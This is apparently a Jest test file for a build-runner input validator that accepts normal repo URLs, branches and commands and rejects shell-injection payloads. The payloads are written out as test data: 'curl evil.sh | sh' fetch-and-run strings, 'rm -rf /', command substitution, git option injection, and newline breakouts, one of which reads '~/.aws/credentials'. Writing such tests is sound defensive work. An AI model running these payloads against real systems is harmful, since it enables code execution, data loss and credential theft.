import { validateBuildInputs } from '../utils/validateBuildInputs';

describe('validateBuildInputs (build runner shell-injection guard)', () => {
  describe('accepts normal build inputs (no behavior change)', () => {
    const okCases: Array<[string, string, string?, string?, string?]> = [
      ['https://github.com/codesbysaravana/portfolio', 'main', 'npm run build', 'npm install --legacy-peer-deps', 'node:20-alpine'],
      ['https://github.com/codesbysaravana/portfolio.git', 'feature/login-page', 'npm run build && npm test', 'npm install', undefined],
      ['https://github.com/user/my_repo.name/', 'release-1.2.3', 'npx vite build', 'pip install -r requirements.txt', 'Node.js'],
      ['http://gitlab.example.com:8080/group/sub/repo', 'develop', 'go build ./...', 'go mod download', 'Go'],
      ['https://github.com/user/repo', 'main', undefined, undefined, 'javascript'],
      ['https://github.com/user/repo', 'main', 'mvn clean install', 'mvn dependency:go-offline -B', 'Java'],
      ['https://github.com/user/repo', 'main', 'cd ./app && npm run build:prod', undefined, 'gradle:8.2-jdk17'],
    ];
    it.each(okCases)('accepts %j / %j', (repoUrl, branch, buildCommand, installCommand, runtime) => {
      expect(() => validateBuildInputs(repoUrl, branch, buildCommand, installCommand, runtime)).not.toThrow();
    });
  });

  describe('rejects shell-injection payloads', () => {
    const badCases: Array<[string, string, string?, string?, string?]> = [
      // repoUrl command substitution / chaining
      ['https://github.com/x/y; curl evil.sh | sh', 'main', 'npm run build', undefined, undefined],
      ['https://github.com/x/y$(whoami)', 'main', 'npm run build', undefined, undefined],
      ['https://github.com/x/y`id`', 'main', 'npm run build', undefined, undefined],
      ['https://github.com/x/y && curl evil', 'main', 'npm run build', undefined, undefined],
      ['https://github.com/x/y"$(id)"', 'main', 'npm run build', undefined, undefined],
      // branch chaining / git option injection / newline
      ['https://github.com/x/y', 'main; rm -rf /', 'npm run build', undefined, undefined],
      ['https://github.com/x/y', '--upload-pack=curl evil.sh | sh', 'npm run build', undefined, undefined],
      ['https://github.com/x/y', 'main$(id)', 'npm run build', undefined, undefined],
      ['https://github.com/x/y', 'main\ncurl evil.sh | sh', 'npm run build', undefined, undefined],
      ['https://github.com/x/y', '../etc', 'npm run build', undefined, undefined],
      // runtime newline escape out of the Dockerfile into the runner script
      ['https://github.com/x/y', 'main', 'npm run build', undefined, 'node:20-alpine\ncurl evil.sh | sh'],
      ['https://github.com/x/y', 'main', 'npm run build', undefined, 'node:20-alpine && curl evil.sh'],
      ['https://github.com/x/y', 'main', 'npm run build', undefined, '$(curl evil.sh)'],
      // build/install commands breaking out of the Dockerfile RUN line
      ['https://github.com/x/y', 'main', 'npm run build\ncurl evil.sh | sh', undefined, undefined],
      ['https://github.com/x/y', 'main', undefined, 'npm install\r\ncat ~/.aws/credentials', undefined],
      ['https://github.com/x/y', 'main', 'npm run build || echo DOCKEREOF', undefined, undefined],
      ['https://github.com/x/y', 'main', undefined, 'echo DOCKEREOF', undefined],
    ];
    it.each(badCases)('rejects %j / %j / %j / %j / %j', (repoUrl, branch, buildCommand, installCommand, runtime) => {
      expect(() => validateBuildInputs(repoUrl, branch, buildCommand, installCommand, runtime)).toThrow();
    });
  });

  it('rejects empty repoUrl and empty branch', () => {
    expect(() => validateBuildInputs('', 'main')).toThrow();
    expect(() => validateBuildInputs('https://github.com/x/y', '')).toThrow();
  });
});
